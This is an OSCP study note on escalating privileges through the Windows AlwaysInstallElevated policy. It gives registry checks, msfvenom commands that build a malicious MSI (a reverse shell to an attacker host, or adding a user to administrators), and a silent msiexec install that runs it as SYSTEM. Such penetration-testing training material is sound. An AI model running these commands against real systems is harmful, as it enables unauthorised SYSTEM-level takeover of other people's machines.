---
title: AlwaysInstallElevated
description: When both AlwaysInstallElevated policy keys are enabled, any MSI installs
  as SYSTEM — build and run a malicious package for a direct SYSTEM shell.
tags:
  - oscp
  - techniques
  - windows
  - privilege-escalation
  - msi
---

# AlwaysInstallElevated

[[OSCP/05-Windows-Escalation/README|Phase guide]] · [[OSCP/05-Windows-Escalation/Windows-Privilege-Escalation|Privesc overview]]

`AlwaysInstallElevated` makes the Windows Installer run **any** MSI as SYSTEM. It is a two-scope policy: **both** the machine (`HKLM`) and current-user (`HKCU`) values must be `0x1` for an unmanaged package to elevate.

## Check both keys

```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated   # machine scope
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated   # user scope
```

Proceed only if both return `0x1`. An unreadable value is unknown, not disabled. PowerUp reports this as `AlwaysInstallElevated` too.

## Build the MSI payload

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=<port> -f msi -o evil.msi   # reverse shell
msfvenom -p windows/x64/exec CMD='net localgroup administrators <user> /add' -f msi -o evil.msi   # add-admin, no listener
```

## Install as SYSTEM

```cmd
msiexec /quiet /qn /i C:\temp\evil.msi      # silent install -> runs as SYSTEM
```

Start your listener first if the MSI is a reverse shell. Confirm `whoami` returns `NT AUTHORITY\SYSTEM`, then uninstall/clean up the test package.
